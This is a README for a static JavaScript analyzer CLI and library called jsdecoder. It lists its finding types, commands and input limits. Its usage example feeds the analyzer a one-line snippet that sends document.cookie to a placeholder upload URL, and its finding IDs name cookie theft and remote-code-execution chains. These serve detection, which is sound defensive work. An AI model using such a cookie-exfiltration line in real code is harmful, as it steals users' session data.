# Embedded JavaScript Analyzer

Analyze JavaScript text for suspicious behavior, format source, and decode printable static Base64 strings. This package treats submitted code as data; it parses source text and does not evaluate, import, or execute it.

## Library API

```js
import { analyze, beautify, decodeStaticStrings } from 'jsdecoder';

const report = analyze("fetch('https://example.test/upload', { body: document.cookie });");
console.log(report.risk, report.findings);

const formatted = await beautify('const value={answer:42};');
const decoded = decodeStaticStrings("const payload='SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==';");
console.log(formatted, decoded.decodedStrings);
```

`analyze(source, { maxSourceBytes })` returns a JSON-serializable report containing findings, indicators, decoded strings, metadata, and a bounded score. The default source limit is 2 MiB measured as UTF-8 bytes. Metadata contains `sourceBytes`, `parsed`, and `diagnostics`. Each finding has a stable `id`, `severity`, `title`, `description`, and optional `location` and `evidence`. Finding IDs are `dynamic-code-execution`, `script-injection`, `websocket`, `network-request`, `sensitive-browser-data`, `obfuscation`, and `remote-code-execution-chain`. Risk labels are `none`, `low`, `medium`, `high`, and `critical`; a critical label indicates a detected combination of a WebSocket message callback and dynamic execution. These are static signals for review, not proof that code is malicious or safe.

## CLI

```sh
jsdecoder analyze suspicious.js
jsdecoder analyze suspicious.js --json
jsdecoder analyze suspicious.js --pretty
jsdecoder analyze suspicious.js --max-bytes 1048576
cat suspicious.js | jsdecoder analyze - --json
jsdecoder beautify input.js
jsdecoder decode input.js
jsdecoder decode input.js --json
```

Commands read a UTF-8 file or stdin (`-`, also the default). `analyze --json` writes compact JSON and `analyze --pretty` writes indented JSON. They can be combined. The default analyze output is a concise human-readable summary. `beautify` writes formatted source (or the original source if it cannot be formatted). `decode` writes each printable decoded string to stdout; `decode --json` writes a JSON object with `decodedStrings` and `diagnostics`. Diagnostics go to stderr, including in JSON modes, and never include stack traces. A source larger than its configured limit is rejected with exit code 2; usage and read errors exit with code 1; successful commands exit with code 0.

## Safety boundary

The CLI reads source as UTF-8 text and passes it to static analysis or formatting routines. It does not run the submitted JavaScript. Input is capped at 2 MiB, each decoded literal at 256 KiB, and total decoded output at 1 MiB. Do not treat static-analysis results as a sandbox or as a substitute for reviewing code in a controlled environment.
